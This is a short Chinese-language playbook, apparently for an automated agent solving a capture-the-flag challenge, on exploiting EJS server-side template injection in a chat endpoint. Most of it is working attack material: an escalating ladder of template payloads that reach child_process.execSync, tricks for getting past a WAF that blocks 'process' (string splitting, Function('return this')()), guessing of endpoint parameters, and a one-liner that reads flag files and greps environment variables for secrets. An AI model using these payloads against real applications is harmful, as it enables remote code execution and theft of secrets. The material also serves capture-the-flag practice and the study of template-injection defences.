# 05 对话框：EJS SSTI，绕开 process/require

确认 SSTI 后**不要在 `process`/`require` 上耗时间**——WAF 拦了。
渲染上下文里特意留了 `class` 和 `base`，遍历 `subclasses()` 能找到 EJS 标准环境没有的构造函数。

## 现成打法
```bash
python3 /workspace/agent/tools/t5_ejs.py --base <URL> --dry-run
python3 /workspace/agent/tools/t5_ejs.py --base <URL>
```
脚本按梯次试：`<%= 7*7 %>` → `<%= typeof base %>` → `<%= base.constructor.constructor('return 1')() %>`
→ 拿 `process` → `mainModule.require('child_process').execSync('cat /flag*')`，
每一档命中就升级下一档，最后打印回显。

## 手工兜底（每档 3 秒）
```bash
python3 tools/webreq.py POST '<URL>/api/chat' --json '{"message":"<%= 7*7 %>"}'
python3 tools/webreq.py POST '<URL>/api/chat' --json '{"message":"<%= typeof base %>"}'
python3 tools/webreq.py POST '<URL>/api/chat' --json '{"message":"<%= base.constructor.constructor('"'"'return process'"'"')().version %>"}'
python3 tools/webreq.py POST '<URL>/api/chat' --json '{"message":"<%= base.constructor.constructor('"'"'return global'"'"')().process.mainModule.require('"'"'child_process'"'"').execSync('"'"'cat /flag*'"'"') %>"}'
```
`process` 被拦时的绕法：
- `globalThis['pro'+'cess']`（拆字符串）；
- `Function('return this')()`（拿到 global）；
- `class` 侧：`<%= class.constructor.constructor('return 1')() %>`；
- 用 `subclasses()` 找到 `Function`：`<%= base.constructor.constructor('return this')().constructor.constructor('return process')() %>`。

参数位置不确定就同时试 `GET /?q=`、`POST /api/chat`、`POST /api/message`、`/chat?message=`。

## 判据
- 成功：回显里出现命令输出（`uid=`、`flag{`）。
- 半成功：`49` 出现但 `process` undefined → 换 `global`/`class` 路径。
- 失败：`<%= 7*7 %>` 原样回显 → 换参数名/换入口，别在某一个端点上耗满 40 秒。

## flag 位置
`/flag`、`/flag.txt`、`process.env.FLAG`、`/app/flag`。三个都试，一条命令里串起来：
`cat /flag* /app/flag 2>/dev/null; echo; env | grep -i flag`
